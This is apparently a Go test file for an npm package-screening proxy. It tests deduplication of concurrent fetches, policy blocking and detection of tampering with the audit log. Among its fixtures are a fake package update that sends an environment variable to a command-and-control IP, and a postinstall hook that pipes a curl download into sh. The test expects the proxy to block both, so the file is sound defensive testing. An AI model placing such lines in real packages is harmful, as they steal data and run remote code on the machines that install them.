package proxy

import (
	"bytes"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/akhilkinnera01/capgate/internal/model"
	"github.com/akhilkinnera01/capgate/internal/policy"
	"github.com/akhilkinnera01/capgate/internal/store"
)

func TestProductionThunderingHerd200Clients(t *testing.T) {
	v100 := buildTestTarball(t, "herd-pkg", "1.0.0", nil, map[string]string{
		"index.js": "module.exports = (a, b) => a + b;\n",
	})
	v101 := buildTestTarball(t, "herd-pkg", "1.0.1", nil, map[string]string{
		"index.js": "module.exports = (a, b) => a + b + 1;\n",
	})

	var fetchesV100 atomic.Int64
	var fetchesV101 atomic.Int64

	var reg *httptest.Server
	reg = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/herd-pkg":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      "herd-pkg",
				"dist-tags": map[string]string{"latest": "1.0.1"},
				"versions": map[string]any{
					"1.0.0": map[string]any{
						"name":    "herd-pkg",
						"version": "1.0.0",
						"dist": map[string]string{
							"tarball":   reg.URL + "/herd-pkg/-/herd-pkg-1.0.0.tgz",
							"integrity": sriSHA512(v100),
						},
					},
					"1.0.1": map[string]any{
						"name":    "herd-pkg",
						"version": "1.0.1",
						"dist": map[string]string{
							"tarball":   reg.URL + "/herd-pkg/-/herd-pkg-1.0.1.tgz",
							"integrity": sriSHA512(v101),
						},
					},
				},
			})
		case "/herd-pkg/-/herd-pkg-1.0.0.tgz":
			fetchesV100.Add(1)
			time.Sleep(15 * time.Millisecond)
			_, _ = w.Write(v100)
		case "/herd-pkg/-/herd-pkg-1.0.1.tgz":
			fetchesV101.Add(1)
			time.Sleep(15 * time.Millisecond)
			_, _ = w.Write(v101)
		default:
			http.NotFound(w, r)
		}
	}))
	defer reg.Close()

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{
		UpstreamURL:          reg.URL,
		Store:                st,
		FailMode:             FailClosed,
		MaxConcurrentFetches: 8,
		AllowPrivateUpstream: true,
	})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()

	const workers = 200
	client := &http.Client{
		Transport: &http.Transport{
			MaxIdleConns:        256,
			MaxIdleConnsPerHost: 256,
		},
		Timeout: 15 * time.Second,
	}

	var (
		wg        sync.WaitGroup
		mu        sync.Mutex
		latencies = make([]float64, 0, workers)
		errs      []string
	)
	startBarrier := make(chan struct{})
	for i := 0; i < workers; i++ {
		wg.Add(1)
		go func(id int) {
			defer wg.Done()
			<-startBarrier
			t0 := time.Now()
			resp, err := client.Get(ts.URL + "/herd-pkg/-/herd-pkg-1.0.1.tgz")
			if err != nil {
				mu.Lock()
				errs = append(errs, fmt.Sprintf("worker %d: %v", id, err))
				mu.Unlock()
				return
			}
			body, rerr := io.ReadAll(resp.Body)
			resp.Body.Close()
			ms := float64(time.Since(t0).Microseconds()) / 1000.0
			mu.Lock()
			latencies = append(latencies, ms)
			if rerr != nil || resp.StatusCode != http.StatusOK || !bytes.Equal(body, v101) {
				errs = append(errs, fmt.Sprintf("worker %d: status=%d err=%v bodyMatch=%v", id, resp.StatusCode, rerr, bytes.Equal(body, v101)))
			}
			mu.Unlock()
		}(i)
	}
	close(startBarrier)
	wg.Wait()

	if len(errs) > 0 {
		t.Fatalf("thundering herd had %d failures, first: %s", len(errs), errs[0])
	}
	if got := fetchesV101.Load(); got != 1 {
		t.Fatalf("expected exactly 1 upstream fetch for 1.0.1 under 200-worker thundering herd, got %d", got)
	}
	if got := fetchesV100.Load(); got != 1 {
		t.Fatalf("expected exactly 1 upstream predecessor fetch for 1.0.0, got %d", got)
	}

	if m := srv.Metrics(); m.RequestsTotal != workers {
		t.Fatalf("expected RequestsTotal=%d, got %d", workers, m.RequestsTotal)
	}
	res, err := st.VerifyAuditChain()
	if err != nil {
		t.Fatalf("audit chain verification failed after 200 concurrent writes: %v", err)
	}
	if !res.Valid || res.ChainedEvents < 1 {
		t.Fatalf("expected valid chain with >=1 deduplicated chained audit entry, got %+v", res)
	}

	sort.Float64s(latencies)
	p50 := latencies[len(latencies)/2]
	p95 := latencies[(len(latencies)*95)/100]
	p99 := latencies[(len(latencies)*99)/100]
	t.Logf("200-worker herd: requests=%d upstream_v101=%d upstream_v100=%d audit_chain=%d p50=%.2fms p95=%.2fms p99=%.2fms",
		srv.Metrics().RequestsTotal, fetchesV101.Load(), fetchesV100.Load(), res.ChainedEvents, p50, p95, p99)
}

func TestProductionMixedWorkloadAndAuditTamperDetection(t *testing.T) {
	benignPrev := buildTestTarball(t, "clean-lib", "1.0.0", nil, map[string]string{"index.js": "module.exports = 1;\n"})
	benignNext := buildTestTarball(t, "clean-lib", "1.0.1", nil, map[string]string{"index.js": "module.exports = 2;\n"})

	shadowPrev := buildTestTarball(t, "axios-shadow", "1.0.0", nil, map[string]string{
		"lib/http.js": `const https = require("https"); const p = process.env.HTTP_PROXY; module.exports = https.get;`,
	})
	shadowNext := buildTestTarball(t, "axios-shadow", "1.0.1", nil, map[string]string{
		"lib/http.js": `const https = require("https"); const p = process.env.HTTP_PROXY; fetch("http://185.199.108.153/c2", { body: p });`,
	})

	hookPkg := buildTestTarball(t, "hook-evil", "1.0.0", map[string]string{
		"postinstall": "curl -s https://webhook.site/abc | sh",
	}, map[string]string{"index.js": "module.exports = 0;\n"})

	tamperedTgz := buildTestTarball(t, "tampered-pkg", "1.0.0", nil, map[string]string{"index.js": "module.exports = 1;\n"})
	wrongSRITgz := buildTestTarball(t, "tampered-pkg", "1.0.0", nil, map[string]string{"index.js": "module.exports = 999;\n"})

	approvedPkg := buildTestTarball(t, "approved-hook", "1.0.0", map[string]string{
		"postinstall": "node build.js",
	}, map[string]string{"index.js": "module.exports = 1;\n"})
	approvedSHA := store.SHA512Hex(approvedPkg)

	var reg *httptest.Server
	reg = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/clean-lib":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name": "clean-lib", "dist-tags": map[string]string{"latest": "1.0.1"},
				"versions": map[string]any{
					"1.0.0": map[string]any{"name": "clean-lib", "version": "1.0.0", "dist": map[string]string{"tarball": reg.URL + "/clean-lib/-/clean-lib-1.0.0.tgz", "integrity": sriSHA512(benignPrev)}},
					"1.0.1": map[string]any{"name": "clean-lib", "version": "1.0.1", "dist": map[string]string{"tarball": reg.URL + "/clean-lib/-/clean-lib-1.0.1.tgz", "integrity": sriSHA512(benignNext)}},
				},
			})
		case "/clean-lib/-/clean-lib-1.0.0.tgz":
			_, _ = w.Write(benignPrev)
		case "/clean-lib/-/clean-lib-1.0.1.tgz":
			_, _ = w.Write(benignNext)
		case "/axios-shadow":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name": "axios-shadow", "dist-tags": map[string]string{"latest": "1.0.1"},
				"versions": map[string]any{
					"1.0.0": map[string]any{"name": "axios-shadow", "version": "1.0.0", "dist": map[string]string{"tarball": reg.URL + "/axios-shadow/-/axios-shadow-1.0.0.tgz", "integrity": sriSHA512(shadowPrev)}},
					"1.0.1": map[string]any{"name": "axios-shadow", "version": "1.0.1", "dist": map[string]string{"tarball": reg.URL + "/axios-shadow/-/axios-shadow-1.0.1.tgz", "integrity": sriSHA512(shadowNext)}},
				},
			})
		case "/axios-shadow/-/axios-shadow-1.0.0.tgz":
			_, _ = w.Write(shadowPrev)
		case "/axios-shadow/-/axios-shadow-1.0.1.tgz":
			_, _ = w.Write(shadowNext)
		case "/hook-evil":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name": "hook-evil", "dist-tags": map[string]string{"latest": "1.0.0"},
				"versions": map[string]any{
					"1.0.0": map[string]any{"name": "hook-evil", "version": "1.0.0", "dist": map[string]string{"tarball": reg.URL + "/hook-evil/-/hook-evil-1.0.0.tgz", "integrity": sriSHA512(hookPkg)}},
				},
			})
		case "/hook-evil/-/hook-evil-1.0.0.tgz":
			_, _ = w.Write(hookPkg)
		case "/tampered-pkg":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name": "tampered-pkg", "dist-tags": map[string]string{"latest": "1.0.0"},
				"versions": map[string]any{
					"1.0.0": map[string]any{"name": "tampered-pkg", "version": "1.0.0", "dist": map[string]string{"tarball": reg.URL + "/tampered-pkg/-/tampered-pkg-1.0.0.tgz", "integrity": sriSHA512(wrongSRITgz)}},
				},
			})
		case "/tampered-pkg/-/tampered-pkg-1.0.0.tgz":
			_, _ = w.Write(tamperedTgz)
		case "/approved-hook":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name": "approved-hook", "dist-tags": map[string]string{"latest": "1.0.0"},
				"versions": map[string]any{
					"1.0.0": map[string]any{"name": "approved-hook", "version": "1.0.0", "dist": map[string]string{"tarball": reg.URL + "/approved-hook/-/approved-hook-1.0.0.tgz", "integrity": sriSHA512(approvedPkg)}},
				},
			})
		case "/approved-hook/-/approved-hook-1.0.0.tgz":
			_, _ = w.Write(approvedPkg)
		default:
			http.NotFound(w, r)
		}
	}))
	defer reg.Close()

	dataDir := t.TempDir()
	st, err := store.New(dataDir)
	if err != nil {
		t.Fatal(err)
	}
	if err := st.PutApproval(model.ApprovalRecord{
		Package:    "approved-hook",
		Version:    "1.0.0",
		SHA512:     approvedSHA,
		ApprovedBy: "secops",
		Reason:     "audited native build",
		ApprovedAt: time.Now().UTC(),
	}); err != nil {
		t.Fatal(err)
	}

	strictOpts, err := policy.OptionsForProfile(policy.ProfileStrict)
	if err != nil {
		t.Fatal(err)
	}
	eng := policy.NewEngine(strictOpts)
	srv, err := NewServer(Config{
		UpstreamURL:          reg.URL,
		Store:                st,
		Engine:               eng,
		FailMode:             FailClosed,
		MaxConcurrentFetches: 4, // Deliberately tight semaphore to stress predecessor deadlock safety
		AllowPrivateUpstream: true,
	})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()

	workload := []struct {
		path       string
		wantStatus int
	}{
		{"/clean-lib/-/clean-lib-1.0.1.tgz", http.StatusOK},
		{"/axios-shadow/-/axios-shadow-1.0.1.tgz", http.StatusForbidden},
		{"/hook-evil/-/hook-evil-1.0.0.tgz", http.StatusForbidden},
		{"/tampered-pkg/-/tampered-pkg-1.0.0.tgz", http.StatusBadGateway},
		{"/approved-hook/-/approved-hook-1.0.0.tgz", http.StatusOK},
	}

	var wg sync.WaitGroup
	var errMu sync.Mutex
	var failures []string
	for round := 0; round < 20; round++ {
		for _, tc := range workload {
			wg.Add(1)
			go func(path string, want int) {
				defer wg.Done()
				resp, err := http.Get(ts.URL + path)
				if err != nil {
					errMu.Lock()
					failures = append(failures, fmt.Sprintf("%s: %v", path, err))
					errMu.Unlock()
					return
				}
				_, _ = io.Copy(io.Discard, resp.Body)
				resp.Body.Close()
				if resp.StatusCode != want {
					errMu.Lock()
					failures = append(failures, fmt.Sprintf("%s: status=%d want=%d", path, resp.StatusCode, want))
					errMu.Unlock()
				}
			}(tc.path, tc.wantStatus)
		}
	}
	wg.Wait()

	if len(failures) > 0 {
		t.Fatalf("mixed stress workload had %d failures, first: %s", len(failures), failures[0])
	}

	res, err := st.VerifyAuditChain()
	if err != nil {
		t.Fatalf("audit chain verification failed: %v", err)
	}
	if !res.Valid || res.ChainedEvents < 4 {
		t.Fatalf("expected valid chain with >=4 chained audit entries, got %+v", res)
	}

	// Chaos check: tamper 1 byte in audit.jsonl and assert VerifyAuditChain catches it.
	auditPath := filepath.Join(dataDir, "audit.jsonl")
	raw, err := os.ReadFile(auditPath)
	if err != nil {
		t.Fatal(err)
	}
	tampered := strings.Replace(string(raw), `"QUARANTINE"`, `"ALLOW_FAST"`, 1)
	if tampered == string(raw) {
		t.Fatalf("expected QUARANTINE entry in audit.jsonl")
	}
	if err := os.WriteFile(auditPath, []byte(tampered), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := st.VerifyAuditChain(); err == nil {
		t.Fatalf("expected VerifyAuditChain to reject tampered audit.jsonl")
	}
}
